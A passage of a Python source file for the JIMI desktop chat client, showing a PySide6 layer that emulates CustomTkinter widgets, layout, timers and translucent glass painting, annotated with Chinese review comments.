# 桌面审阅：历史桌面入口：前半段在 PySide6 上模拟旧 CustomTkinter 控件，后半段保留账号、聊天、AI 与更新业务。
# 桌面审阅：本文件导入即会迁移本地配置、启动心跳、创建窗口并进入主循环；静态工具只能解析源码，不能用 import 做无副作用检查。
# 桌面审阅：同名导航函数在下方多次重新定义；正常启动后使用最后一次绑定，旧段落保留为历史实现。
import os
import threading
import time
import ctypes
from ctypes import wintypes
from types import SimpleNamespace
from PySide6.QtCore import (Qt, QTimer, QEasingCurve, QPropertyAnimation,
                            QParallelAnimationGroup, QRect, QRectF, QPoint, QPointF, QSize,
                            Property, Signal, QObject, QEvent, QThread)
from PySide6.QtGui import (QColor, QPainter, QPainterPath, QLinearGradient, QConicalGradient, QPen,
                           QFont, QFontDatabase, QFontMetrics, QPixmap, QImage, QBrush, QPalette,
                               QRegion, QCursor, QKeySequence, QShortcut)
from PySide6.QtWidgets import (QApplication, QWidget, QLabel, QLineEdit, QTextEdit,
                               QAbstractButton, QCheckBox, QProgressBar, QScrollArea,
                               QVBoxLayout, QHBoxLayout, QGridLayout, QFileDialog, QMenu, QSplitter,
                               QGraphicsEffect, QGraphicsBlurEffect, QGraphicsDropShadowEffect, QGraphicsOpacityEffect,
                               QSizePolicy, QDialog, QInputDialog, QMessageBox)
import webbrowser
import json
import requests
import sys
import subprocess
import gc
import hashlib
import re
import io
import colorsys
import tempfile
import mimetypes
import uuid
import traceback
import shutil
from pathlib import Path
from jimi_desktop_account import agree_registration_policies, gate_account, show_appeals, show_policies
from jimi_desktop_credentials import DesktopLoginStore
from jimi_desktop_media import MEDIA_CHOICES, attachment_filename, save_chat_attachment, upload_chat_media
from jimi_desktop_personalization import DesktopPersonalization, show_desktop_personalization
from jimi_desktop_library import DesktopLibrary
from jimi_desktop_tools import open_feedback, open_plus
from jimi_feature_flags import chat_upload_flags, effective_enabled, normalize_flags
from jimi_server_connection import DIRECT_SERVER_URL, LEGACY_SERVER_URL

try:
    from jimi_desktop_functions import register_function_scheme, show_desktop_functions
    register_function_scheme()
except ImportError:
    show_desktop_functions = None
PYSIDE6_ANIMATION_AVAILABLE = True

# 政企合规功能依赖库
import socket
import cv2
import base64
import asyncio

# 系统托盘依赖库
import pystray
from PIL import Image, ImageDraw, ImageEnhance, ImageGrab

if __name__ == "__main__" and sys.argv[1:] == ["--check-runtime"]:
    # Inspect the actual bundled Windows platform plugin without starting any services or UI.
    from OpenSSL import SSL
    from PySide6.QtWebEngineWidgets import QWebEngineView

    app = QApplication(["JIMI Runtime Check", "-platform", "windows"])
    view = QWebEngineView()
    del view
    sys.exit(0)


# =====================================================================
# 【PySide6 液体玻璃 UI 运行层】
# 这一层仅承接原有界面控件、布局、主线程调度与动画；网络、账号、聊天、
# AI、更新及本地数据逻辑继续使用下方原实现。
# =====================================================================
_QT_APPEARANCE_MODE = "light"


# 桌面审阅：兼容浅色/深色二元颜色和透明值；无效输入回退只是绘制容错，不改变存储中的主题设置。
def _qt_color(value, fallback="#FFFFFF"):
    if isinstance(value, (tuple, list)):
        value = value[1] if _QT_APPEARANCE_MODE == "dark" and len(value) > 1 else value[0]
    if value in (None, "transparent"):
        return QColor(0, 0, 0, 0)
    color = QColor(str(value))
    return color if color.isValid() else QColor(fallback)


def _qt_font(value):
    if isinstance(value, QFont):
        return value
    if not isinstance(value, (tuple, list)):
        return QFont("Microsoft YaHei UI", 10)
    family = str(value[0]) if value else "Microsoft YaHei UI"
    size = float(value[1]) if len(value) > 1 else 10.0
    # 原 Tk 字号直接映射到 Qt 后在高 DPI 下会显得过大；分段收敛，
    # 保留标题层级，同时为按钮、列表与密集表单腾出空间。
    if size >= 24:
        size *= 0.82
    elif size >= 16:
        size *= 0.88
    elif size >= 12:
        size *= 0.90
    font = QFont(family)
    font.setPointSizeF(max(9.0, size))
    if len(value) > 2:
        style = str(value[2]).lower()
        font.setBold("bold" in style)
        font.setItalic("italic" in style)
    return font


def _rgba(color, alpha=None):
    color = QColor(color)
    if alpha is not None:
        color.setAlpha(max(0, min(255, int(alpha))))
    return color


class ACCENT_POLICY(ctypes.Structure):
    _fields_ = [
        ("AccentState", wintypes.DWORD),
        ("AccentFlags", wintypes.DWORD),
        ("GradientColor", wintypes.DWORD),
        ("AnimationId", wintypes.DWORD),
    ]


class WINDOWCOMPOSITIONATTRIBDATA(ctypes.Structure):
    _fields_ = [
        ("Attribute", wintypes.DWORD),
        ("Data", ctypes.c_void_p),
        ("SizeOfData", ctypes.c_size_t),
    ]


# 桌面审阅：Windows 窗口材质属于平台增强；调用失败应回退到已有绘制，不能把材质成功作为业务启动条件。
def enable_windows_acrylic(widget):
    """使用 Win32 DWM 与窗口合成 API 开启真实 Acrylic/BlurBehind。"""
    if sys.platform != "win32":
        return False
    hwnd = int(widget.winId())
    applied = False
    try:
        # ACCENT_ENABLE_ACRYLICBLURBEHIND；GradientColor 使用 AABBGGRR。
        accent = ACCENT_POLICY(4, 2, 0x99181410 if _QT_APPEARANCE_MODE == "dark" else 0x66F8F4EE, 0)
        data = WINDOWCOMPOSITIONATTRIBDATA(
            19, ctypes.cast(ctypes.pointer(accent), ctypes.c_void_p), ctypes.sizeof(accent)
        )
        setter = ctypes.windll.user32.SetWindowCompositionAttribute
        setter.argtypes = [wintypes.HWND, ctypes.POINTER(WINDOWCOMPOSITIONATTRIBDATA)]
        setter.restype = wintypes.BOOL
        applied = bool(setter(hwnd, ctypes.byref(data)))
    except Exception:
        applied = False
    try:
        dwm = ctypes.windll.dwmapi
        dark_title = ctypes.c_int(int(_QT_APPEARANCE_MODE == "dark"))
        dwm.DwmSetWindowAttribute(hwnd, 20, ctypes.byref(dark_title), ctypes.sizeof(dark_title))
        backdrop = ctypes.c_int(3)
        dwm.DwmSetWindowAttribute(hwnd, 38, ctypes.byref(backdrop), ctypes.sizeof(backdrop))
        applied = True
    except Exception:
        pass
    return applied


# 桌面审阅：最小化实现 Tk StringVar 的值与写入回调协议；回调直接同步调用，不自动切换到 Qt 主线程。
class StringVar(QObject):
    def __init__(self, value=""):
        super().__init__()
        self._value = str(value)
        self._callbacks = []

    def get(self):
        return self._value

    def set(self, value):
        value = str(value)
        if value == self._value:
            return
        self._value = value
        for callback in tuple(self._callbacks):
            callback("value", "", "write")

    def trace_add(self, _mode, callback):
        self._callbacks.append(callback)
        return str(id(callback))


class _FileDialog:
    @staticmethod
    def askopenfilename(**kwargs):
        title = kwargs.get("title", "选择文件")
        initial = kwargs.get("initialdir", "")
        filters = kwargs.get("filetypes", ())
        qt_filters = []
        for label, pattern in filters:
            qt_filters.append(f"{label} ({pattern})")
        filename, _ = QFileDialog.getOpenFileName(None, title, initial, ";;".join(qt_filters))
        return filename


filedialog = _FileDialog()


class _CompatEvent:
    def __init__(self, widget, qt_event=None):
        self.widget = widget
        self.qt_event = qt_event


# 桌面审阅：把有限的 Qt 鼠标、焦点、回车事件映射成旧绑定名；返回 False 保留 Qt 默认处理，兼容范围不是完整 Tk 事件语义。
class _BindingFilter(QObject):
    EVENT_NAMES = {
        QEvent.Type.MouseButtonPress: "<Button-1>",
        QEvent.Type.FocusIn: "<FocusIn>",
        QEvent.Type.FocusOut: "<FocusOut>",
    }

    def __init__(self, owner):
        super().__init__(owner)
        self.owner = owner

    def eventFilter(self, watched, event):
        name = self.EVENT_NAMES.get(event.type())
        if event.type() == QEvent.Type.KeyPress and event.key() in (Qt.Key.Key_Return, Qt.Key.Key_Enter):
            name = "<Return>"
        if name and name in self.owner._bindings:
            try:
                self.owner._bindings[name](_CompatEvent(self.owner, event))
            except Exception as exc:
                root_widget = globals().get("root")
                if root_widget and hasattr(root_widget, "report_callback_exception"):
                    root_widget.report_callback_exception(type(exc), exc, exc.__traceback__)
        return False


class _ParentResizeFilter(QObject):
    def __init__(self, child):
        super().__init__(child)
        self.child = child

    def eventFilter(self, watched, event):
        if event.type() == QEvent.Type.Resize:
            self.child._apply_place()
        return False


class _GlobalBindingFilter(QObject):
    def __init__(self, root_widget):
        super().__init__(root_widget)
        self.root_widget = root_widget

    def eventFilter(self, watched, event):
        if event.type() == QEvent.Type.MouseButtonPress:
            callback = self.root_widget._global_bindings.get("<Button-1>")
            if callback and isinstance(watched, QWidget):
                try:
                    callback(_CompatEvent(watched, event))
                except Exception:
                    pass
        return False


# 桌面审阅：兼容层同时维护逻辑父子树和 Qt 所有权：旧业务用逻辑树遍历，布局与释放最终仍由 Qt 执行。
# 桌面控件名沿用了早期界面的调用习惯，实际布局和绘制由 Qt 完成。排查尺寸时先看
# pack / place 如何翻译为 Qt 布局，再看 _apply_options；不要把 Flet 的 expand 等参数
# 直接带进来。侧栏与工作区的装配入口是 show_main_app。
class _CompatWidget:
    def _compat_init(self, logical_parent=None, **options):
        self._logical_parent = logical_parent
        self._logical_children = []
        self._bindings = {}
        self._options = dict(options)
        self._manager = ""
        self._place_options = {}
        self._pack_layout = None
        self._pack_sequence = []
        self._pack_info = {}
        self._grid_layout = None
        self._animation_refs = []
        self._binding_filter = _BindingFilter(self)
        self.installEventFilter(self._binding_filter)
        if logical_parent is not None and hasattr(logical_parent, "_logical_children"):
            logical_parent._logical_children.append(self)
        # Tk 控件创建后只有经过 pack/place/grid 才可见；Qt 子控件默认会随父级显示。
        # 先隐藏可避免尚未启用的群设置、@、加载条等控件堆在父级左上角。
        self.hide()

    def _layout_target(self):
        return getattr(self, "_content", self)

    def _get_pack_layout(self, side="top"):
        target = self._layout_target()
        layout = getattr(self, "_pack_layout", None)
        if layout is None:
            layout = QHBoxLayout(target) if side in ("left", "right") else QVBoxLayout(target)
            margins = getattr(self, "_pack_layout_margins", (0, 0, 0, 0))
            layout.setContentsMargins(*margins)
            layout.setSpacing(0)
            if hasattr(self, "_content") or getattr(self, "_pack_align_top", False):
                layout.setAlignment(Qt.AlignmentFlag.AlignTop)
            self._pack_layout = layout
        return layout

    # 桌面审阅：pack 记录顺序、边缘与伸展意图后重排父布局；多次 pack 会移动既有项，不复制业务控件。
    def pack(self, **kwargs):
        parent = self._logical_parent
        if parent is None:
            self.show()
            return self
        side = kwargs.get("side", "top")
        parent._get_pack_layout(side)
        self._pack_info = dict(kwargs)
        before = kwargs.get("before")
        if self in parent._pack_sequence:
            parent._pack_sequence.remove(self)
        if before in parent._pack_sequence:
            parent._pack_sequence.insert(parent._pack_sequence.index(before), self)
        else:
            parent._pack_sequence.append(self)
        fill = kwargs.get("fill")
        if fill in ("x", "both"):
            self.setSizePolicy(QSizePolicy.Policy.Expanding, self.sizePolicy().verticalPolicy())
        if fill in ("y", "both"):
            self.setSizePolicy(self.sizePolicy().horizontalPolicy(), QSizePolicy.Policy.Expanding)
        self._manager = "pack"
        parent._rebuild_packed_children()
        self.show()
        return self

    # 桌面审阅：只移除布局项并按记录重放，保留控件本身；底部/右侧项前的弹性空白用于模拟 Tk 的停靠行为。
    def _rebuild_packed_children(self):
        layout = self._pack_layout
        if layout is None:
            return
        while layout.count():
            layout.takeAt(0)
        packed = [child for child in self._pack_sequence
                  if getattr(child, "_manager", "") == "pack"]
        vertical = isinstance(layout, QVBoxLayout)
        start_sides = ("top", "left")
        end_sides = ("bottom", "right")
        start_items = [child for child in packed
                       if child._pack_info.get("side", "top") in start_sides]
        end_items = [child for child in packed
                     if child._pack_info.get("side", "top") in end_sides]

        def alignment_for(info):
            anchor = info.get("anchor")
            if anchor == "nw":
                return Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignTop
            if anchor == "ne":
                return Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignTop
            if anchor == "sw":
                return Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignBottom
            if anchor == "se":
                return Qt.AlignmentFlag.AlignRight | Qt.AlignmentFlag.AlignBottom
            if anchor == "n":
                return Qt.AlignmentFlag.AlignTop
            if anchor == "s":
                return Qt.AlignmentFlag.AlignBottom
            if anchor == "w":
                return Qt.AlignmentFlag.AlignLeft
            if anchor == "e":
                return Qt.AlignmentFlag.AlignRight
            if anchor == "center":
                return Qt.AlignmentFlag.AlignCenter
            return Qt.AlignmentFlag(0)

        def add_item(child):
            info = child._pack_info
            pad = info.get("pady" if vertical else "padx", 0)
            first, second = pad if isinstance(pad, (tuple, list)) else (pad, pad)
            if first:
                layout.addSpacing(int(first))
            layout.addWidget(child, 1 if info.get("expand") else 0, alignment_for(info))
            if second:
                layout.addSpacing(int(second))

        for child in start_items:
            add_item(child)
        if end_items and not any(child._pack_info.get("expand") for child in start_items + end_items):
            layout.addStretch(1)
        for child in end_items:
            add_item(child)

    def pack_forget(self):
        parent = self._logical_parent
        self._manager = ""
        if parent is not None and getattr(parent, "_pack_layout", None):
            if self in parent._pack_sequence:
                parent._pack_sequence.remove(self)
            parent._rebuild_packed_children()
        self.hide()

    def pack_propagate(self, _value):
        return None

    def grid(self, **kwargs):
        parent = self._logical_parent
        target = parent._layout_target()
        if getattr(parent, "_grid_layout", None) is None:
            parent._grid_layout = QGridLayout(target)
            parent._grid_layout.setContentsMargins(0, 0, 0, 0)
            parent._grid_layout.setSpacing(6)
        row = int(kwargs.get("row", 0))
        column = int(kwargs.get("column", 0))
        row_span = int(kwargs.get("rowspan", 1))
        col_span = int(kwargs.get("columnspan", 1))
        parent._grid_layout.addWidget(self, row, column, row_span, col_span)
        self._manager = "grid"
        self.show()
        return self

    def grid_columnconfigure(self, column, weight=0):
        if self._grid_layout is None:
            self._grid_layout = QGridLayout(self._layout_target())
        self._grid_layout.setColumnStretch(int(column), int(weight))

    # 桌面审阅：相对定位依赖父窗口 Resize 过滤器重新计算；place 与 pack/grid 的管理状态由兼容字段区分。
    def place(self, **kwargs):
        self._place_options = dict(kwargs)
        parent = self._logical_parent
        if parent is not None:
            self._parent_resize_filter = _ParentResizeFilter(self)
            parent.installEventFilter(self._parent_resize_filter)
        self._manager = "place"
        self._apply_place()
        self.show()
        self.raise_()
        return self

    def place_configure(self, **kwargs):
        self._place_options.update(kwargs)
        self._manager = "place"
        self._apply_place()
        self.show()

    def _apply_place(self):
        parent = self._logical_parent
        if parent is None:
            return
        opts = self._place_options
        pw, ph = max(parent.width(), 1), max(parent.height(), 1)
        hint = self.sizeHint()
        width = int(opts.get("width", hint.width()))
        height = int(opts.get("height", hint.height()))
        if opts.get("relwidth"):
            width = int(pw * float(opts["relwidth"])) + int(opts.get("width", 0))
        if opts.get("relheight"):
            height = int(ph * float(opts["relheight"])) + int(opts.get("height", 0))
        x = int(opts.get("x", 0) + pw * float(opts.get("relx", 0)))
        y = int(opts.get("y", 0) + ph * float(opts.get("rely", 0)))
        anchor = opts.get("anchor")
        if anchor in ("center", "c"):
            x -= width // 2
            y -= height // 2
        elif anchor == "n":
            x -= width // 2
        elif anchor == "s":
            x -= width // 2
            y -= height
        elif anchor == "e":
            x -= width
            y -= height // 2
        elif anchor == "w":
            y -= height // 2
        elif anchor == "ne":
            x -= width
        elif anchor == "se":
            x -= width
            y -= height
        elif anchor == "sw":
            y -= height
        self.setGeometry(x, y, max(width, 1), max(height, 1))

    def place_forget(self):
        self._manager = ""
        self.hide()

    # 桌面审阅：吞掉的是控件已被 Qt 释放时的 RuntimeError；其他异常仍上报，调用者也仍须通过 root.after 回到主线程。
    def configure(self, **kwargs):
        self._options.update(kwargs)
        try:
            self._apply_options(kwargs)
            self.update()
        except RuntimeError:
            # 网络线程返回时页面可能已切换并释放；过期 UI 更新应静默丢弃。
            return

    config = configure

    def _apply_options(self, options):
        if "width" in options:
            self.setFixedWidth(int(options["width"]))
        if "height" in options:
            self.setFixedHeight(int(options["height"]))
        if "state" in options:
            self.setEnabled(options["state"] not in ("disabled", "readonly"))
        if "font" in options:
            self.setFont(_qt_font(options["font"]))

    def cget(self, key):
        if key == "text" and hasattr(self, "text"):
            return self.text()
        return self._options.get(key)

    def bind(self, sequence, callback):
        self._bindings[sequence] = callback
        return str(id(callback))

    # 桌面审阅：子控件的延时任务统一托管给根窗口，所以销毁子控件不会自动取消已经排队的业务回调。
    def after(self, delay, callback=None, *args):
        root_widget = globals().get("root")
        if root_widget is None:
            return None
        return root_widget.after(delay, callback, *args)

    def after_idle(self, callback, *args):
        root_widget = globals().get("root")
        if root_widget is None:
            return None
        return root_widget.after_idle(callback, *args)

    def after_cancel(self, job_id):
        root_widget = globals().get("root")
        if root_widget is not None and job_id is not None:
            root_widget.after_cancel(job_id)

    def winfo_children(self):
        return [child for child in self._logical_children if child is not None]

    def winfo_exists(self):
        try:
            return not bool(self.testAttribute(Qt.WidgetAttribute.WA_DeleteOnClose) and not self.isVisible())
        except RuntimeError:
            return False

    def winfo_manager(self):
        return self._manager

    def winfo_width(self):
        return self.width()

    def winfo_height(self):
        return self.height()

    def winfo_rootx(self):
        return self.mapToGlobal(QPoint(0, 0)).x()

    def winfo_rooty(self):
        return self.mapToGlobal(QPoint(0, 0)).y()

    def winfo_class(self):
        if isinstance(self, QLineEdit):
            return "Entry"
        if isinstance(self, QTextEdit):
            return "Text"
        if isinstance(self, QLabel):
            return "Label"
        return "Frame"

    def focus_set(self):
        self.setFocus(Qt.FocusReason.OtherFocusReason)

    def tkraise(self):
        self.show()
        self.raise_()

    def lift(self):
        self.raise_()

    # 桌面审阅：先从逻辑父树摘除、隐藏并解除 Qt 父级，再请求事件循环延迟销毁；回调须自行避免访问已失效控件。
    def destroy(self):
        self._manager = ""
        parent = self._logical_parent
        if parent is not None and hasattr(parent, "_logical_children"):
            try:
                parent._logical_children.remove(self)
            except ValueError:
                pass
        self.hide()
        self.setParent(None)
        self.deleteLater()


# 桌面审阅：跨线程 UI 入口：QueuedConnection 把定时器创建和回调执行交给根窗口所属线程。
class _UiDispatcher(QObject):
    dispatch = Signal(int, str, object)

    def __init__(self, owner):
        super().__init__(owner)
        self.owner = owner
        self.dispatch.connect(self._schedule, Qt.ConnectionType.QueuedConnection)

    def _schedule(self, delay, job_id, callback):
        timer = QTimer(self.owner)
        timer.setSingleShot(True)
        timer.timeout.connect(lambda: self.owner._run_after_job(job_id, callback))
        self.owner._after_jobs[job_id] = timer
        timer.start(max(0, int(delay)))


class CTk(QWidget, _CompatWidget):
    def __init__(self):
        self._app = QApplication.instance() or QApplication(sys.argv)
        self._app.setStyle("Fusion")
        for font_path in (r"C:\Windows\Fonts\msyh.ttc", r"C:\Windows\Fonts\msyhbd.ttc"):
            if os.path.isfile(font_path):
                QFontDatabase.addApplicationFont(font_path)
        self._app.setFont(QFont("Microsoft YaHei UI", 10))
        super().__init__()
        self._compat_init(None, fg_color="#EEF3FA")
        self._after_jobs = {}
        self._after_serial = 0
        self._dispatcher = _UiDispatcher(self)
        self._global_bindings = {}
        self._global_filter = _GlobalBindingFilter(self)
        self._app.installEventFilter(self._global_filter)
        self._close_callback = None
        # Windows owns the resize border, title-bar buttons and snap gestures.
        self.setWindowFlags(Qt.WindowType.Window)
        self.setMouseTracking(True)
        self.setMinimumSize(760, 540)

    def title(self, value):
        self.setWindowTitle(value)

    def geometry(self, value):
        match = re.match(r"(\d+)x(\d+)", str(value))
        if match:
            self.resize(int(match.group(1)), int(match.group(2)))

    def _apply_options(self, options):
        _CompatWidget._apply_options(self, options)

    # 桌面审阅：返回的任务编号先通过信号排队，之后才写入 _after_jobs；立即取消与调度尚未落地之间存在窗口。
    def after(self, delay, callback=None, *args):
        self._after_serial += 1
        job_id = f"qt-after-{self._after_serial}"
        if callback is None:
            callback = lambda: None
        bound = lambda: callback(*args)
        self._dispatcher.dispatch.emit(int(delay), job_id, bound)
        return job_id

    def after_idle(self, callback, *args):
        return self.after(0, callback, *args)

    # 桌面审阅：这里只能取消已经创建的 QTimer；没有另存尚在 dispatch 队列中的取消标记。
    def after_cancel(self, job_id):
        timer = self._after_jobs.pop(job_id, None)
        if timer is not None:
            timer.stop()
            timer.deleteLater()

    # 桌面审阅：触发后先从任务表删除并释放计时器，再调用业务；异常交由统一 UI 错误钩子处理。
    def _run_after_job(self, job_id, callback):
        timer = self._after_jobs.pop(job_id, None)
        if timer is not None:
            timer.deleteLater()
        try:
            callback()
        except Exception as exc:
            hook = getattr(self, "report_callback_exception", None)
            if hook:
                hook(type(exc), exc, exc.__traceback__)
            else:
                traceback.print_exc()

    def update_idletasks(self):
        self._app.processEvents()

    def bind_all(self, sequence, callback):
        self._global_bindings[sequence] = callback

    def protocol(self, name, callback):
        if name == "WM_DELETE_WINDOW":
            self._close_callback = callback

    def withdraw(self):
        self.hide()

    def deiconify(self):
        self.showNormal()
        self.raise_()
        self.activateWindow()

    def mainloop(self):
        self.show()
        QTimer.singleShot(0, lambda: enable_windows_acrylic(self))
        return self._app.exec()

    def destroy(self):
        self.hide()
        self._app.quit()

    def closeEvent(self, event):
        if self._close_callback:
            event.ignore()
            self._close_callback()
        else:
            event.accept()

    def paintEvent(self, _event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        rect = QRectF(self.rect())
        gradient = QLinearGradient(rect.topLeft(), rect.bottomLeft())
        if _QT_APPEARANCE_MODE == "dark":
            # 深色亚克力必须全程使用同色相的中性黑灰。浅色模式的白色
            # 高光参与透明合成后会变成大面积灰雾和横向色带。
            base = _qt_color(self._options.get("fg_color", "#0E1116"))
            gradient.setColorAt(0.0, QColor(25, 30, 39, 214))
            base.setAlpha(202)
            gradient.setColorAt(0.46, base)
            gradient.setColorAt(1.0, QColor(9, 12, 17, 222))
        else:
            base = _qt_color(self._options.get("fg_color", "#EEF3FA"))
            base.setAlpha(122)
            gradient.setColorAt(0.0, QColor(255, 255, 255, 72))
            gradient.setColorAt(0.48, base)
            gradient.setColorAt(1.0, QColor(226, 233, 242, 118))
        painter.fillRect(rect, gradient)


# 桌面审阅：玻璃卡片的缩放、悬停和抬升是纯绘制状态；动画对象需要保留引用，完成或替换时再释放。
class _LiquidSurface(QWidget, _CompatWidget):
    def __init__(self, parent=None, **kwargs):
        super().__init__(parent)
        self._compat_init(parent, **kwargs)
        self._surface_scale = 1.0
        self._hover_glow = 0.0
        self._lift_amount = 0.0
        self._property_animations = {}
        self.setAttribute(Qt.WidgetAttribute.WA_TranslucentBackground, True)
        self.setMouseTracking(True)
        self._apply_options(kwargs)
        elevated = (kwargs.get("width") is not None and kwargs.get("height") is not None)
        compact_rail = kwargs.get("width", 1000) <= 180
        if kwargs.get("fg_color", "transparent") != "transparent" and (elevated or compact_rail):
            shadow = QGraphicsDropShadowEffect(self)
            shadow.setBlurRadius(28)
            shadow.setOffset(0, 8)
            shadow.setColor(QColor(8, 22, 52, 32))
            self.setGraphicsEffect(shadow)

    def getSurfaceScale(self):
        return self._surface_scale

    def setSurfaceScale(self, value):
        self._surface_scale = float(value)
        self.update()

    surfaceScale = Property(float, getSurfaceScale, setSurfaceScale)

    def getHoverGlow(self):
        return self._hover_glow

    def setHoverGlow(self, value):
        self._hover_glow = float(value)
        self.update()

    hoverGlow = Property(float, getHoverGlow, setHoverGlow)

    def getLiftAmount(self):
        return self._lift_amount

    def setLiftAmount(self, value):
        self._lift_amount = float(value)
        self.update()

    liftAmount = Property(float, getLiftAmount, setLiftAmount)

    def _animate_property(self, name, end, duration, easing):
        key = bytes(name)
        previous = self._property_animations.pop(key, None)
        if previous is not None:
            previous.stop()
            if previous in self._animation_refs:
                self._animation_refs.remove(previous)
            previous.deleteLater()
        animation = QPropertyAnimation(self, name, self)
        animation.setDuration(duration)
        animation.setEndValue(end)
        animation.setEasingCurve(easing)
        self._property_animations[key] = animation
        animation.finished.connect(
            lambda: self._property_animations.pop(key, None)
            if self._property_animations.get(key) is animation else None)
        animation.finished.connect(lambda: self._animation_refs.remove(animation)
                                   if animation in self._animation_refs else None)
        self._animation_refs.append(animation)
        animation.start()

    def enterEvent(self, event):
        if "<Button-1>" in self._bindings:
            self._animate_property(b"hoverGlow", 1.0, 180, QEasingCurve.Type.OutCubic)
            self._animate_property(b"liftAmount", 2.0, 180, QEasingCurve.Type.OutCubic)
        super().enterEvent(event)

    def leaveEvent(self, event):
        if "<Button-1>" in self._bindings:
            self._animate_property(b"hoverGlow", 0.0, 180, QEasingCurve.Type.OutCubic)
            self._animate_property(b"liftAmount", 0.0, 180, QEasingCurve.Type.OutCubic)
        super().leaveEvent(event)

    def mousePressEvent(self, event):
        if event.button() == Qt.MouseButton.LeftButton and "<Button-1>" in self._bindings:
            self._animate_property(b"surfaceScale", 0.975, 90, QEasingCurve.Type.OutCubic)
        super().mousePressEvent(event)

    def mouseReleaseEvent(self, event):
        if self._surface_scale < 0.999:
            spring = QEasingCurve(QEasingCurve.Type.OutBack)
            spring.setOvershoot(1.05)
            self._animate_property(b"surfaceScale", 1.0, 240, spring)
        super().mouseReleaseEvent(event)

    def _surface_path(self, rect, radius):
        path = QPainterPath()
        path.addRoundedRect(rect, radius, radius)
        return path

    def paintEvent(self, _event):
        fg = self._options.get("fg_color", "transparent")
        if fg == "transparent":
            return
        painter = QPainter(self)
        painter.setRenderHint(QPainter.RenderHint.Antialiasing, True)
        painter.translate(self.width() / 2, self.height() / 2 - self._lift_amount)
        painter.scale(self._surface_scale, self._surface_scale)
        painter.translate(-self.width() / 2, -self.height() / 2)
        rect = QRectF(self.rect()).adjusted(1.5, 1.5, -1.5, -1.5)
        configured_radius = max(0.0, float(self._options.get("corner_radius", 24)))
        radius = min(configured_radius, max(0.0, rect.width() / 2.0),
                     max(0.0, rect.height() / 2.0))
        path = self._surface_path(rect, radius)
        gradient = QLinearGradient(rect.topLeft(), rect.bottomLeft())
        tint = _qt_color(fg)
        desktop_surface = self._options.get("desktop_surface")
        if desktop_surface in ("legacy", "new"):
            gradient.setColorAt(0.0, tint)
            gradient.setColorAt(1.0, tint if desktop_surface == "new" else tint.darker(103))
        elif _QT_APPEARANCE_MODE == "dark":
            top = QColor(tint).lighter(128)
            top.setAlpha(176 + int(8 * self._hover_glow))
            tint.setAlpha(184)
            bottom = QColor(tint).darker(126)
            bottom.setAlpha(196)
            gradient.setColorAt(0.0, top)
            gradient.setColorAt(0.48, tint)
            gradient.setColorAt(1.0, bottom)
        else:
            tint.setAlpha(116)
            gradient.setColorAt(0.0, QColor(255, 255, 255,
                                            38 + int(10 * self._hover_glow)))
            gradient.setColorAt(0.52, tint)
            gradient.setColorAt(1.0, QColor(222, 229, 240, 58))
        painter.fillPath(path, gradient)
        painter.save()
        painter.setClipPath(path)
        painter.setPen(QPen(QColor(255, 255, 255,
                                      6 if _QT_APPEARANCE_MODE == "dark" else 10), 1))
        for index in range(0 if desktop_surface in ("legacy", "new") else 44):
            x = int(rect.left()) + ((index * 43 + 11) % max(1, int(rect.width())))
            y = int(rect.top()) + ((index * 29 + 7) % max(1, int(rect.height())))
            painter.drawPoint(x, y)
        painter.restore()
        edge_width = int(self._options.get("border_width", 1))
        if edge_width > 0 and not bool(self._options.get("no_edge", False)):
            quiet_border = bool(self._options.get("quiet_border", False))
            border = _qt_color(self._options.get("border_color", "#FFFFFF"))
            if _QT_APPEARANCE_MODE == "dark":
                edge_alpha = 58 if quiet_border else 96
            else:
                # 浅色磨砂面靠低对比灰蓝边缘与下方接触阴影区分层级；
                # 仍保持比按钮和文字弱，避免重新变成生硬描边。
                edge_alpha = 92 if quiet_border else 142
            border.setAlpha(edge_alpha + int(22 * self._hover_glow))
            painter.setPen(QPen(border, edge_width))
            painter.drawPath(path)
            # 磨砂玻璃只保留低反差漫射亮边，避免液态高光造成视觉噪声。
            highlight_alpha = ((16 if quiet_border else 25)
                               if _QT_APPEARANCE_MODE == "dark"
                               else (28 if quiet_border else 48))
            painter.setPen(QPen(QColor(255, 255, 255,
                                          highlight_alpha + int(14 * self._hover_glow)), 1))
            painter.drawLine(int(rect.left() + radius), int(rect.top()), int(rect.right() - radius), int(rect.top()))
            painter.drawLine(int(rect.left()), int(rect.top() + radius), int(rect.left()), int(rect.bottom() - radius))
            if _QT_APPEARANCE_MODE != "dark":
                contact_shadow = QColor(56, 76, 108, 22 if quiet_border else 34)
                painter.setPen(QPen(contact_shadow, 1.0))
                painter.drawLine(int(rect.left() + radius), int(rect.bottom()),
                                 int(rect.right() - radius), int(rect.bottom()))
                painter.drawLine(int(rect.right()), int(rect.top() + radius),
                                 int(rect.right()), int(rect.bottom() - radius))


class CTkFrame(_LiquidSurface):
    pass


# 桌面审阅：通讯录行将阴影宿主与可点击内容分开，避免裁剪悬停阴影；业务单/双击由下方点击计时逻辑处理。
class DesktopNavigationRail(CTkFrame):
    """Keep navigation on the left and give the conversation more room in narrow windows."""

    def __init__(self, parent, **options):
        super().__init__(parent, **options)
        self.setObjectName("jimiDesktopNavigation")
        window = self.window()
        self._fit_window(window.width())
        window.installEventFilter(self)

    def _fit_window(self, width):
        target = 148 if width >= 1040 else (132 if width >= 880 else 64)
        if self.minimumWidth() != target:
            self.setFixedWidth(target)
            self.parentWidget().setFixedWidth(target)

    def eventFilter(self, watched, event):
        if event.type() == QEvent.Type.Resize and watched is self.window():
            self._fit_window(event.size().width())
        return super().eventFilter(watched, event)


class DesktopPageHost(CTkFrame):
    def resizeEvent(self, event):
        super().resizeEvent(event)
        page = globals().get("current_frame")
        if not globals().get("is_animating") and _widget_exists(page) and page.parentWidget() is self:
            page.setGeometry(self.rect())


class ContactListRow(CTkFrame):
    """联系人整行悬浮面：卡片、文字与徽标作为一个整体抬升。"""

    def __init__(self, parent=None, command=None, rest_y=5, **kwargs):
        super().__init__(parent, **kwargs)
        self._contact_command = command
        self._contact_rest_y = int(rest_y)
        self._contact_hover = 0.0
        self._contact_hover_animation = None
        self._contact_shadow = None
        self._contact_pressed = False
        self.setCursor(Qt.CursorShape.PointingHandCursor)

    def attach_shadow_host(self, host):
        """阴影挂在留有安全空间的宿主上，避免滚动区裁掉环形柔光。"""
        shadow = QGraphicsDropShadowEffect(host)
        shadow.setBlurRadius(18.0)
